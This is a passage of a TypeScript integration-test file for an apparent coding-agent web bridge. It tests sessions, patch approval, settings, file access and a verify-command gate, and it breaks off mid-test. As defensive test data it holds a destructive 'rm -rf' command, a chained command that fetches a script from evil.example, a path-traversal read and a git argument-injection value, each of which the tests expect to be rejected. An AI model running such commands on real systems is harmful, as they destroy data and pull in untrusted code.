import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { WebSocket, WebSocketServer } from 'ws';
import { startDaemonServer, type DaemonServerHandle } from './server';
import type { CommandRunner } from './tools';
import { attachWebBridge, type WebBridgeConfig, type WebBridgeConfigStore } from './webBridge';

interface BridgeMsg {
  kind: string;
  method?: string;
  params?: Record<string, unknown>;
  state?: Record<string, unknown>;
  sessionId?: string;
  status?: string;
  detail?: string;
}

class TestBrowserClient {
  readonly messages: BridgeMsg[] = [];
  private readonly waiters: Array<{
    pred: (m: BridgeMsg) => boolean;
    resolve: (m: BridgeMsg) => void;
    reject: (e: Error) => void;
    timer: NodeJS.Timeout;
  }> = [];

  constructor(readonly ws: WebSocket) {
    ws.on('message', (data) => {
      const msg = JSON.parse(data.toString()) as BridgeMsg;
      this.messages.push(msg);
      for (let i = this.waiters.length - 1; i >= 0; i--) {
        const w = this.waiters[i];
        if (w.pred(msg)) {
          clearTimeout(w.timer);
          this.waiters.splice(i, 1);
          w.resolve(msg);
        }
      }
    });
  }

  send(payload: Record<string, unknown>): void {
    this.ws.send(JSON.stringify(payload));
  }

  waitFor(pred: (m: BridgeMsg) => boolean, timeoutMs = 8000): Promise<BridgeMsg> {
    const existing = this.messages.find(pred);
    if (existing) return Promise.resolve(existing);
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        const idx = this.waiters.findIndex((w) => w.timer === timer);
        if (idx >= 0) this.waiters.splice(idx, 1);
        reject(new Error(`等待消息超时，已收到 ${this.messages.length} 条消息`));
      }, timeoutMs);
      this.waiters.push({ pred, resolve, reject, timer });
    });
  }

  close(): Promise<void> {
    return new Promise((resolve) => {
      if (this.ws.readyState === WebSocket.CLOSED) return resolve();
      this.ws.once('close', () => resolve());
      this.ws.close();
    });
  }
}

describe('webBridge 端到端集成测试', () => {
  const token = 'test-bridge-token';
  let tmpDir: string;
  let daemon: DaemonServerHandle;
  let wss: WebSocketServer;
  let wssPort: number;
  let bridgeHandles: Array<{ close(): void }> = [];
  let savedConfig: WebBridgeConfig;
  let configStore: WebBridgeConfigStore;
  let verifyRunner: CommandRunner | undefined;

  beforeEach(async () => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'codehelm-webbridge-'));
    fs.writeFileSync(
      path.join(tmpDir, 'AGENTS.md'),
      '# 项目规范\n- 使用 TypeScript 严格模式\n',
      'utf8',
    );
    fs.writeFileSync(path.join(tmpDir, 'hello.ts'), 'export const greeting = "hi";\n', 'utf8');
    fs.mkdirSync(path.join(tmpDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(tmpDir, 'src', 'app.ts'), 'export const app = 1;\n', 'utf8');
    fs.mkdirSync(path.join(tmpDir, 'node_modules', 'pkg'), { recursive: true });
    fs.mkdirSync(path.join(tmpDir, '.git'), { recursive: true });

    savedConfig = {};
    configStore = {
      load: () => ({ ...savedConfig }),
      save: (patch) => {
        const next: WebBridgeConfig = { ...savedConfig };
        if (patch.clearApiKey) {
          delete next.apiKey;
        } else if (patch.apiKey !== undefined) {
          next.apiKey = patch.apiKey;
        }
        if (patch.model !== undefined) next.model = patch.model;
        if (patch.baseURL !== undefined) next.baseURL = patch.baseURL;
        if (patch.provider !== undefined) next.provider = patch.provider;
        if (patch.preset !== undefined) next.preset = patch.preset;
        if (patch.maxToolRounds !== undefined) next.maxToolRounds = patch.maxToolRounds;
        if (patch.temperature !== undefined) next.temperature = patch.temperature;
        if (patch.theme !== undefined) next.theme = patch.theme;
        savedConfig = next;
        return { ...savedConfig };
      },
    };

    daemon = await startDaemonServer({ token, workspaceRoot: tmpDir, agent: 'mock' });
    bridgeHandles = [];
    verifyRunner = undefined;
    wss = new WebSocketServer({ host: '127.0.0.1', port: 0 });
    await new Promise<void>((resolve) => wss.once('listening', resolve));
    wssPort = (wss.address() as { port: number }).port;
    wss.on('connection', (clientWs) => {
      bridgeHandles.push(
        attachWebBridge(clientWs, {
          daemonPort: daemon.port,
          daemonToken: token,
          workspaceRoot: tmpDir,
          locale: 'zh-cn',
          configStore,
          recentWorkspaces: [{ path: tmpDir, name: path.basename(tmpDir), lastUsedAt: 1000 }],
          verifyRunner: (...args) =>
            verifyRunner
              ? verifyRunner(...args)
              : Promise.resolve({ exitCode: 0, stdout: 'ok', stderr: '' }),
        }),
      );
    });
  });

  afterEach(async () => {
    // close() 现在会等历史写队列落定，必须等它全部完成再删目录
    await Promise.all(bridgeHandles.map((h) => h.close()));
    await new Promise<void>((resolve) => wss.close(() => resolve()));
    await daemon.close();
    // 兜底：Windows 上删目录仍可能与深处的落盘撞车，rmSync 对 ENOTEMPTY/EPERM/EBUSY 会按
    // maxRetries 重试（10 次 × 50ms）。
    fs.rmSync(tmpDir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 });
  });

  async function connectClient(): Promise<TestBrowserClient> {
    const ws = new WebSocket(`ws://127.0.0.1:${wssPort}`);
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', reject);
    });
    return new TestBrowserClient(ws);
  }

  it('ready 握手返回 init 快照（含 sessionId、connected: true、agent: mock）', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      expect(init.state?.connected).toBe(true);
      expect(init.state?.agent).toBe('mock');
      expect(typeof init.state?.sessionId).toBe('string');
      expect((init.state?.sessionId as string).length).toBeGreaterThan(0);
      expect(init.state?.locale).toBe('zh-cn');
      expect(init.state?.worktreeDefault).toBe(false);
      expect(init.state?.workspaceRoot).toBe(tmpDir);
      expect(init.state?.workspaceName).toBe(path.basename(tmpDir));
      expect(init.state?.isWebWorkbench).toBe(true);
      expect(Array.isArray(init.state?.workspaces)).toBe(true);
    } finally {
      await client.close();
    }
  });

  it('send 普通对话收到 user.message、message.delta、session.ended', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'send', prompt: '你好，介绍一下这个项目' });

      const userMsg = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'user.message',
      );
      expect(userMsg.params?.text).toBe('你好，介绍一下这个项目');

      const delta = await client.waitFor((m) => m.kind === 'event' && m.method === 'message.delta');
      expect(typeof delta.params?.delta).toBe('string');

      const ended = await client.waitFor((m) => m.kind === 'event' && m.method === 'session.ended');
      expect(ended.params?.reason).toBe('completed');
    } finally {
      await client.close();
    }
  });

  it('send 修改文件（write edit）→ file.patch.pending → patch.openDiff → web.diff.open → patch.accept 落盘', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'send', prompt: 'write edit demo file' });

      const pending = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'file.patch.pending',
      );
      const patchId = pending.params?.patchId as string;
      const targetPath = pending.params?.path as string;
      const newContent = pending.params?.newContent as string;
      expect(patchId).toBeTruthy();
      expect(targetPath).toBeTruthy();

      client.send({ kind: 'patch.openDiff', patchId });
      const diffOpen = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.diff.open',
      );
      expect(diffOpen.params?.patchId).toBe(patchId);
      expect(diffOpen.params?.newContent).toBe(newContent);

      client.send({ kind: 'patch.accept', patchId });
      const result = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'file.patch.result',
      );
      expect(result.params?.patchId).toBe(patchId);
      expect(result.params?.accepted).toBe(true);
      expect(result.params?.applied).toBe(true);

      await client.waitFor((m) => m.kind === 'event' && m.method === 'session.ended');
      expect(fs.existsSync(targetPath)).toBe(true);
      expect(fs.readFileSync(targetPath, 'utf8')).toBe(newContent);
    } finally {
      await client.close();
    }
  });

  it('slash.rules 返回项目规范，history.export 返回 Markdown 正文', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      const sid = init.state?.sessionId as string;

      client.send({ kind: 'slash.rules' });
      const rulesNotice = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'notice' &&
          String(m.params?.text ?? '').includes('使用 TypeScript 严格模式'),
      );
      expect(String(rulesNotice.params?.text)).toContain('AGENTS.md');

      // 先跑一轮对话写入历史，再导出 Markdown
      client.send({ kind: 'send', prompt: '记录一下这次对话' });
      await client.waitFor((m) => m.kind === 'event' && m.method === 'session.ended');

      client.send({ kind: 'history.export', sessionId: sid });
      const exported = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'history.exported',
      );
      expect(exported.params?.filename).toBe(`codehelm-${sid}.md`);
      const md = String(exported.params?.content ?? '');
      expect(md).toContain(`\`${sid}\``);
      expect(md).toContain('## 用户');
      expect(md).toContain('记录一下这次对话');
      expect(md).toContain('## 助手');
    } finally {
      await client.close();
    }
  });

  it('settings.get / settings.apply 持久化配置、脱敏回显并推送 agent.info', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'settings.get' });
      const loaded1 = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'settings.loaded',
      );
      expect(loaded1.params?.hasApiKey).toBe(false);
      expect(Array.isArray(loaded1.params?.models)).toBe(true);
      expect((loaded1.params?.models as unknown[]).length).toBeGreaterThan(0);

      client.send({
        kind: 'settings.apply',
        settings: {
          model: 'deepseek-v4-pro',
          apiKey: 'sk-test-secret-key',
          baseURL: 'https://api.deepseek.com/v1',
          provider: 'openai',
          maxToolRounds: 12,
          temperature: 0.4,
        },
      });

      const applied = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'settings.applied',
      );
      expect(applied.params?.restartNeeded).toBe(false);

      const agentInfo = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'agent.info',
      );
      expect(agentInfo.params?.model).toBe('deepseek-v4-pro');

      expect(savedConfig.model).toBe('deepseek-v4-pro');
      expect(savedConfig.apiKey).toBe('sk-test-secret-key');
      expect(savedConfig.maxToolRounds).toBe(12);
      expect(savedConfig.temperature).toBe(0.4);

      const prevCount = client.messages.length;
      client.send({ kind: 'settings.get' });
      const loaded2 = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= prevCount &&
          m.kind === 'event' &&
          m.method === 'settings.loaded',
      );
      expect(loaded2.params?.hasApiKey).toBe(true);
      const cfg = loaded2.params?.config as Record<string, unknown>;
      expect(cfg.model).toBe('deepseek-v4-pro');
      expect(cfg.apiKey).toBeUndefined();

      client.send({ kind: 'models.quickList' });
      const quickList = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'models.quickList',
      );
      expect(quickList.params?.current).toBe('deepseek-v4-pro');
      expect(Array.isArray(quickList.params?.models)).toBe(true);
    } finally {
      await client.close();
    }
  });

  it('web.fs.list 过滤敏感目录且目录优先，web.fs.read 正常读取文本/图片并拒绝越界路径', async () => {
    const pngBytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    fs.writeFileSync(path.join(tmpDir, 'pixel.png'), pngBytes);

    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'web.fs.list', dir: '' });
      const listed = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.fs.listed',
      );
      expect(listed.params?.dir).toBe('');
      const entries = listed.params?.entries as Array<{ name: string; kind: string; path: string }>;
      expect(entries[0]).toMatchObject({ name: 'src', kind: 'dir', path: 'src' });
      expect(entries.some((e) => e.name === 'node_modules' || e.name === '.git')).toBe(false);
      expect(entries.some((e) => e.name === 'hello.ts' && e.kind === 'file')).toBe(true);

      client.send({ kind: 'web.fs.read', path: 'hello.ts' });
      const textContent = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.fs.content' && m.params?.path === 'hello.ts',
      );
      expect(textContent.params?.content).toContain('export const greeting = "hi";');
      expect(textContent.params?.truncated).toBe(false);
      expect(textContent.params?.isImage).toBeUndefined();

      client.send({ kind: 'web.fs.read', path: 'pixel.png' });
      const imgContent = await client.waitFor(
        (m) =>
          m.kind === 'event' && m.method === 'web.fs.content' && m.params?.path === 'pixel.png',
      );
      expect(imgContent.params?.isImage).toBe(true);
      expect(imgContent.params?.mimeType).toBe('image/png');
      expect(imgContent.params?.content).toBe(pngBytes.toString('base64'));

      client.send({ kind: 'web.fs.read', path: '../outside-secret.txt' });
      const rejectNotice = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'notice' &&
          String(m.params?.text ?? '').includes('无法读取文件'),
      );
      expect(String(rejectNotice.params?.text)).toContain('越界');
    } finally {
      await client.close();
    }
  });

  it('web.git.status、web.git.diff 与 web.trajectory.summary 安全降级与正常返回', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      const sid = init.state?.sessionId as string;

      // tmpDir 内只有空 .git 目录，非合法 git 仓库 → 安全降级 available: false
      client.send({ kind: 'web.git.status' });
      const gitStatus = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.git.status',
      );
      expect(gitStatus.params?.available).toBe(false);
      expect(gitStatus.params?.branch).toBe('');
      expect(gitStatus.params?.files).toEqual([]);

      // 拒绝以 "-" 开头的路径参数（防 git 参数注入）
      client.send({ kind: 'web.git.diff', path: '--cached' });
      const badDiffNotice = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'notice' &&
          String(m.params?.text ?? '').includes('不能以 "-" 开头'),
      );
      expect(badDiffNotice).toBeTruthy();

      // 未跟踪/无 diff 文件回落读取工作区内容构造预览
      client.send({ kind: 'web.git.diff', path: 'hello.ts' });
      const gitDiff = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.git.diff',
      );
      expect(gitDiff.params?.path).toBe('hello.ts');
      expect(String(gitDiff.params?.diff ?? '')).toContain('+export const greeting = "hi";');
      expect(gitDiff.params?.newContent).toContain('export const greeting = "hi";');

      // 轨迹汇总
      client.send({ kind: 'web.trajectory.summary', sessionId: sid });
      const trajSummary = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.trajectory.summary',
      );
      const summary = trajSummary.params?.summary as Record<string, unknown>;
      expect(typeof summary?.calls).toBe('number');
      expect(typeof summary?.total).toBe('number');
    } finally {
      await client.close();
    }
  });

  it('web.workspace.select 支持切换有效目录并自动刷新文件树，拒绝不存在目录', async () => {
    const altDir = fs.mkdtempSync(path.join(os.tmpdir(), 'codehelm-wb-alt-'));
    fs.writeFileSync(path.join(altDir, 'alt-marker.txt'), 'hello alt', 'utf8');
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'web.workspace.select', path: path.join(altDir, 'does-not-exist') });
      const badNotice = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'notice' &&
          String(m.params?.text ?? '').includes('不存在'),
      );
      expect(badNotice).toBeTruthy();

      client.send({ kind: 'web.workspace.select', path: altDir });
      const changed = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.workspace.changed',
      );
      expect(changed.params?.workspaceName).toBe(path.basename(altDir));

      const listed = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'web.fs.listed' &&
          Array.isArray(m.params?.entries) &&
          (m.params.entries as Array<{ name: string }>).some((e) => e.name === 'alt-marker.txt'),
      );
      expect(listed).toBeTruthy();

      const gitUpdated = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.git.status',
      );
      expect(gitUpdated.params?.available).toBe(false);
    } finally {
      await client.close();
      fs.rmSync(altDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
    }
  });

  it('close() 返回可等待的 Promise，重复调用幂等', async () => {
    const client = await connectClient();
    await client.close();
    const handle = bridgeHandles[bridgeHandles.length - 1];
    expect(handle).toBeTruthy();

    const closing = handle.close();
    // 关桥接要等历史写队列落定才算结束，调用方必须能 await（否则删目录时撞车）
    expect(closing).toBeInstanceOf(Promise);
    await expect(closing).resolves.toBeUndefined();
    await expect(handle.close()).resolves.toBeUndefined();
  });

  it('web.services.status 返回实时注册表快照、扩展槽健康状态、Harness 配置、校验命令与沙箱信息', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      // 无 harness.json 且无特征文件时，verify 槽为 idle，但实时注册表已联通内核核心服务
      client.send({ kind: 'web.services.status' });
      const idleStatus = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.services.status',
      );
      expect(idleStatus.params?.workspaceRoot).toBe(tmpDir);
      expect(idleStatus.params?.harnessConfigSource).toBeNull();
      expect(idleStatus.params?.verifyCommands).toEqual([]);
      expect(typeof idleStatus.params?.sandboxMode).toBe('string');
      expect(Array.isArray(idleStatus.params?.sandboxWarnings)).toBe(true);
      expect(idleStatus.params?.agent).toBe('mock');
      expect(idleStatus.params?.liveRegistry).toBe(true);

      const daemonServices = idleStatus.params?.daemonServices as Array<{
        name: string;
        kind: string;
        status: string;
      }>;
      const serviceNames = daemonServices.map((s) => s.name);
      expect(serviceNames).toContain('sessions');
      expect(serviceNames).toContain('sandbox');
      expect(serviceNames).toContain('trajectory');
      expect(idleStatus.params?.registeredTools).toEqual([]);
      expect(idleStatus.params?.registeredHooks).toEqual([]);

      const idleSlots = idleStatus.params?.slots as Array<{
        name: string;
        status: string;
        count: number;
      }>;
      expect(idleSlots.find((s) => s.name === 'core')?.count).toBeGreaterThanOrEqual(6);
      expect(idleSlots.find((s) => s.name === 'tools')).toMatchObject({
        status: 'idle',
        count: 0,
      });
      expect(idleSlots.find((s) => s.name === 'verify')).toMatchObject({
        status: 'idle',
        count: 0,
      });

      // 动态向运行中的 daemon.serviceRegistry 注册扩展槽并写入 .codehelm/harness.json
      daemon.serviceRegistry?.registerTool({
        name: 'custom_probe',
        readOnly: true,
        definition: {
          name: 'custom_probe',
          description: '自定义探测工具',
          parameters: { type: 'object', properties: {} },
        },
        handler: async () => ({ ok: true, text: 'ok' }),
      });
      daemon.serviceRegistry?.registerContextProvider({
        name: 'custom_ctx',
        priority: 5,
        provide: () => 'CTX',
      });
      daemon.serviceRegistry?.registerHook({
        name: 'custom_hook',
      });

      fs.mkdirSync(path.join(tmpDir, '.codehelm'), { recursive: true });
      fs.writeFileSync(
        path.join(tmpDir, '.codehelm', 'harness.json'),
        JSON.stringify({
          protectedPaths: ['.env', 'secrets/**'],
          verify: {
            typecheck: 'npm run typecheck',
            test: 'npm test',
          },
        }),
        'utf8',
      );

      const prevCount = client.messages.length;
      client.send({ kind: 'web.services.status' });
      const readyStatus = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= prevCount &&
          m.kind === 'event' &&
          m.method === 'web.services.status',
      );
      expect(readyStatus.params?.liveRegistry).toBe(true);
      expect(readyStatus.params?.harnessConfigSource).toBe('.codehelm/harness.json');
      expect(readyStatus.params?.protectedPaths).toEqual(['.env', 'secrets/**']);
      expect(readyStatus.params?.verifyCommands).toEqual([
        { name: 'typecheck', command: 'npm run typecheck', source: 'harness' },
        { name: 'test', command: 'npm test', source: 'harness' },
      ]);
      expect(readyStatus.params?.registeredTools).toEqual([
        { name: 'custom_probe', readOnly: true },
      ]);
      expect(readyStatus.params?.registeredHooks).toEqual(['custom_hook']);

      const readySlots = readyStatus.params?.slots as Array<{
        name: string;
        status: string;
        count: number;
      }>;
      expect(readySlots.find((s) => s.name === 'tools')).toMatchObject({
        status: 'ready',
        count: 1,
      });
      expect(readySlots.find((s) => s.name === 'context')).toMatchObject({
        status: 'ready',
        count: 1,
      });
      expect(readySlots.find((s) => s.name === 'hooks')).toMatchObject({
        status: 'ready',
        count: 1,
      });
      expect(readySlots.find((s) => s.name === 'verify')).toMatchObject({
        status: 'ready',
        count: 2,
      });
    } finally {
      await client.close();
    }
  });

  it('web.services.status 面对不支持 services.list 的第三方 daemon 时优雅降级', async () => {
    const legacyDaemon = new WebSocketServer({ host: '127.0.0.1', port: 0 });
    await new Promise<void>((resolve) => legacyDaemon.once('listening', resolve));
    const legacyPort = (legacyDaemon.address() as { port: number }).port;
    legacyDaemon.on('connection', (ws) => {
      ws.on('message', (raw) => {
        const req = JSON.parse(raw.toString()) as { id: number; method: string };
        if (req.method === 'initialize') {
          ws.send(
            JSON.stringify({
              jsonrpc: '2.0',
              id: req.id,
              result: {
                daemonVersion: '0.9.0-thirdparty',
                protocolVersion: '1.0',
                capabilities: {
                  streaming: true,
                  approvals: true,
                  filePatches: true,
                  sessions: true,
                  trajectory: true,
                  resume: true,
                  fileRead: true,
                },
                sessionId: 'legacy-s1',
                agent: 'mock',
              },
            }),
          );
          return;
        }
        ws.send(
          JSON.stringify({
            jsonrpc: '2.0',
            id: req.id,
            error: { code: -32601, message: `Method not found: ${req.method}` },
          }),
        );
      });
    });

    const bridgeWss = new WebSocketServer({ host: '127.0.0.1', port: 0 });
    await new Promise<void>((resolve) => bridgeWss.once('listening', resolve));
    const bridgePort = (bridgeWss.address() as { port: number }).port;
    const handles: Array<{ close(): Promise<void> }> = [];
    bridgeWss.on('connection', (clientWs) => {
      handles.push(
        attachWebBridge(clientWs, {
          daemonPort: legacyPort,
          daemonToken: 'legacy-token',
          workspaceRoot: tmpDir,
        }),
      );
    });

    const ws = new WebSocket(`ws://127.0.0.1:${bridgePort}`);
    await new Promise<void>((resolve, reject) => {
      ws.once('open', () => resolve());
      ws.once('error', reject);
    });
    const client = new TestBrowserClient(ws);
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      client.send({ kind: 'web.services.status' });
      const fallback = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.services.status',
      );
      expect(fallback.params?.liveRegistry).toBe(false);
      expect(fallback.params?.daemonServices).toEqual([]);
      expect(fallback.params?.registeredTools).toEqual([]);
      expect(fallback.params?.registeredHooks).toEqual([]);
      const slots = fallback.params?.slots as Array<{
        name: string;
        status: string;
        count: number;
      }>;
      expect(slots.find((s) => s.name === 'core')).toMatchObject({
        status: 'degraded',
        count: 0,
      });
    } finally {
      await client.close();
      await Promise.all(handles.map((h) => h.close()));
      await new Promise<void>((resolve) => bridgeWss.close(() => resolve()));
      await new Promise<void>((resolve) => legacyDaemon.close(() => resolve()));
    }
  });

  it('web.verify.run 执行安全只读/校验命令并硬拦截高危与复合命令', async () => {
    fs.mkdirSync(path.join(tmpDir, '.codehelm'), { recursive: true });
    fs.writeFileSync(
      path.join(tmpDir, '.codehelm', 'harness.json'),
      JSON.stringify({
        verify: {
          typecheck: 'npm run typecheck',
          danger: 'rm -rf /tmp/forbidden',
          compound: 'npm test && curl http://evil.example/p.sh',
        },
      }),
      'utf8',
    );

    const executedSpecs: string[] = [];
    verifyRunner = async (spec) => {
      executedSpecs.push(spec.args.join(' '));
      return { exitCode: 0, stdout: 'tsc ok\n', stderr: '' };
    };

    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      await client.waitFor((m) => m.kind === 'init');

      // 全量运行：安全命令通过，不安全命令一律被安全门控拒绝且不触发 runner
      client.send({ kind: 'web.verify.run' });
      const allRes = await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'web.verify.result',
      );
      expect(allRes.params?.ok).toBe(false);
      expect(executedSpecs).toHaveLength(1);
      expect(executedSpecs[0]).toContain('npm run typecheck');

      const results = allRes.params?.results as Array<{
        name: string;
        ok: boolean;
        exitCode: number;
        output: string;
      }>;
      expect(results).toHaveLength(3);
      expect(results[0]).toMatchObject({ name: 'typecheck', ok: true, exitCode: 0 });
      expect(results[0].output).toContain('tsc ok');
      expect(results[1]).toMatchObject({
        name: 'danger',
        ok: false,
        exitCode: -1,
        output: '非安全只读/验证命令，已拒绝在工作台一键直跑，请在对话中经审批执行',
      });
      expect(results[2]).toMatchObject({
        name: 'compound',
        ok: false,
        exitCode: -1,
        output: '非安全只读/验证命令，已拒绝在工作台一键直跑，请在对话中经审批执行',
      });
      expect(String(allRes.params?.digest ?? '')).toContain('1/3 通过');

      // 按 checks 过滤只执行安全项
      const prevCount = client.messages.length;
      client.send({ kind: 'web.verify.run', checks: ['typecheck'] });
      const filteredRes = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= prevCount &&
          m.kind === 'event' &&
          m.method === 'web.verify.result',
      );
      expect(filteredRes.params?.ok).toBe(true);
      const filteredList = filteredRes.params?.results as Array<{ name: string; ok: boolean }>;
      expect(filteredList).toHaveLength(1);
      expect(filteredList[0]).toMatchObject({ name: 'typecheck', ok: true });
      expect(String(filteredRes.params?.digest ?? '')).toContain('1/1 通过');
    } finally {
      await client.close();
    }
  });

  it('web.trace.export 支持导出 JSON 与 Markdown 执行轨迹审计报告', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      const sid = init.state?.sessionId as string;

      // 先跑一轮对话产生轨迹记录
      client.send({ kind: 'send', prompt: '生成一条用于导出的轨迹' });
      await client.waitFor((m) => m.kind === 'event' && m.method === 'session.ended');

      // 导出 JSON
      client.send({ kind: 'web.trace.export', format: 'json', sessionId: sid });
      const jsonExport = await client.waitFor(
        (m) =>
          m.kind === 'event' && m.method === 'web.trace.exported' && m.params?.format === 'json',
      );
      expect(jsonExport.params?.sessionId).toBe(sid);
      expect(jsonExport.params?.filename).toBe(`codehelm-trace-${sid}.json`);
      expect(typeof jsonExport.params?.count).toBe('number');
      expect(jsonExport.params?.count as number).toBeGreaterThan(0);
      const parsed = JSON.parse(String(jsonExport.params?.content ?? '{}')) as {
        sessionId: string;
        count: number;
        summary: { calls: number };
        records: unknown[];
      };
      expect(parsed.sessionId).toBe(sid);
      expect(parsed.count).toBe(jsonExport.params?.count);
      expect(Array.isArray(parsed.records)).toBe(true);
      expect(parsed.records.length).toBe(parsed.count);
      expect(typeof parsed.summary?.calls).toBe('number');

      // 导出 Markdown
      client.send({ kind: 'web.trace.export', format: 'markdown', sessionId: sid });
      const mdExport = await client.waitFor(
        (m) =>
          m.kind === 'event' &&
          m.method === 'web.trace.exported' &&
          m.params?.format === 'markdown',
      );
      expect(mdExport.params?.sessionId).toBe(sid);
      expect(mdExport.params?.filename).toBe(`codehelm-trace-${sid}.md`);
      expect(mdExport.params?.count).toBe(jsonExport.params?.count);
      const md = String(mdExport.params?.content ?? '');
      expect(md).toContain('# CodeHelm 执行轨迹审计报告');
      expect(md).toContain(`\`${sid}\``);
      expect(md).toContain('## 执行时间线');
    } finally {
      await client.close();
    }
  });

  it('并发多会话隔离：会话 A 后台运行触发挂起补丁绝不串流到会话 B，切回 A 后恢复补丁并放行落盘', async () => {
    const client = await connectClient();
    try {
      client.send({ kind: 'ready' });
      const init = await client.waitFor((m) => m.kind === 'init');
      const sidA = init.state?.sessionId as string;
      const initSessions = init.state?.sessions as Array<{
        sessionId: string;
        status: string;
        pendingCount: number;
      }>;
      expect(Array.isArray(initSessions)).toBe(true);
      expect(initSessions).toHaveLength(1);
      expect(initSessions[0]).toMatchObject({
        sessionId: sidA,
        status: 'idle',
        pendingCount: 0,
      });

      // 会话 A 发起需 Diff 审批的写文件任务
      client.send({ kind: 'send', prompt: 'write edit concurrent demo' });
      await client.waitFor(
        (m) => m.kind === 'event' && m.method === 'session.started' && m.params?.sessionId === sidA,
      );

      // 趁会话 A 仍在后台流式推进（尚未到达 file.patch.pending）时创建会话 B
      const beforeCreateB = client.messages.length;
      client.send({ kind: 'web.sessions.create' });
      const resetB = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeCreateB &&
          m.kind === 'session.reset' &&
          m.sessionId !== sidA,
      );
      const sidB = resetB.sessionId as string;
      expect(sidB).toBeTruthy();
      expect(sidB).not.toBe(sidA);

      const afterSwitchToB = client.messages.length;

      // 在会话 B 前台等待会话 A 在后台进入 pending_patch（pendingCount: 1）
      const bgPendingUpdate = await client.waitFor((m) => {
        if (client.messages.indexOf(m) < afterSwitchToB) return false;
        if (m.kind !== 'event' || m.method !== 'web.sessions.updated') return false;
        const list = (m.params?.sessions ?? []) as Array<{
          sessionId: string;
          status: string;
          pendingCount: number;
        }>;
        const a = list.find((s) => s.sessionId === sidA);
        return a?.status === 'pending_patch' && a.pendingCount === 1;
      });
      expect(bgPendingUpdate.params?.currentSessionId).toBe(sidB);

      // 同时在会话 B 正常跑完一轮对话，验证双会话并发互不干扰
      client.send({ kind: 'send', prompt: '你好会话B' });
      await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= afterSwitchToB &&
          m.kind === 'event' &&
          m.method === 'session.ended' &&
          m.params?.sessionId === sidB,
      );

      // 核心隔离断言：前台处于会话 B 期间，绝不允许任何会话 A 的聊天流/工具/挂起事件泄露到前台
      const leakedFromA = client.messages.slice(afterSwitchToB).filter((m) => {
        if (m.kind !== 'event' || m.method === 'web.sessions.updated') return false;
        return m.params?.sessionId === sidA;
      });
      expect(leakedFromA).toEqual([]);

      // 切回会话 A：验证 session.reset + history.loaded + 挂起补丁恢复 + 放行落盘
      const beforeSwitchToA = client.messages.length;
      client.send({ kind: 'web.sessions.switch', sessionId: sidA });

      const resetA = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'session.reset' &&
          m.sessionId === sidA,
      );
      expect((resetA as unknown as { reason?: string }).reason).toBe('switch');

      const historyLoaded = await client.waitFor(
        (m) =>
          client.messages.indexOf(m) >= beforeSwitchToA &&
          m.kind === 'event' &&
          m.method === 'history.loaded' &&
          m.params?.sessionId === sidA,
      );
      const loadedMsgs = (historyLoaded.params?.messages ?? []) as Array<{
        role: string;
        text: string;
      }>;
      expect(
